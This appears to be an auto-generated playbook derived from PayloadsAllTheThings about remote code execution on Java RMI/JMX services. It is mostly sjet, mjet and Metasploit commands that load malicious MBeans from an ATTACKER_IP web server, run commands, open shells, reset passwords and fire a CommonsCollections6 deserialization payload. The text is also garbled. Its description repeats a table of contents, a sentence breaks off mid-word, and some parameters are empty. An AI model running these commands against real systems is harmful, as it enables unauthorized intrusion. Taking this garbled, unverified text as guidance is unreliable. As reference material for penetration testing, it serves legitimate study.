# Java RMI

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EAC5D5542D987DDC`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Java RMI/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Java%20RMI/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Detection Methodology RCE using beanshooter RCE using sjet/mjet RCE using Metasploit References

## Concept

Tools Detection Methodology RCE using beanshooter RCE using sjet/mjet RCE using Metasploit References

## Objective

Reproduce the documented solution for Java RMI and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Remote Command Execution
- RCE using Metasploit

## Tools

nmap, netcat, file

## Phases

### analysis: Remote Command Execution

The attack involves the following steps: Starting a web server that hosts the MLet and a JAR file with the malicious MBeans Creating a instance of the MBean javax.management.loading.MLet on the target server, using JMX Invoking the getMBeansFromURL method of the MBean instance, passing the webserver URL as parameter. The JMX service will connect to the http server and parse the MLet file. The JMX service downloads and loades the JAR files that were referenced in the MLet file, making the malicio

```bash
jython sjet.py TARGET_IP TARGET_PORT super_secret install http://ATTACKER_IP:8000 8000
jython sjet.py TARGET_IP TARGET_PORT super_secret command "ls -la"
jython sjet.py TARGET_IP TARGET_PORT super_secret shell
jython sjet.py TARGET_IP TARGET_PORT super_secret password this-is-the-new-password
jython sjet.py TARGET_IP TARGET_PORT super_secret uninstall
jython mjet.py --jmxrole admin --jmxpassword adminpassword TARGET_IP TARGET_PORT deserialize CommonsCollections6 "touch /tmp/xxx"

jython mjet.py TARGET_IP TARGET_PORT install super_secret http://ATTACKER_IP:8000 8000
jython mjet.py TARGET_IP TARGET_PORT command super_secret "whoami"
jython mjet.py TARGET_IP TARGET_PORT command super_secret shell
```

### exploitation: RCE using Metasploit

Perform the documented RCE using Metasploit step.

```bash
use exploit/multi/misc/java_rmi_server
set RHOSTS 
set RPORT 
# configure also the payload if needed
run
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Java RMI/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Java%20RMI/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
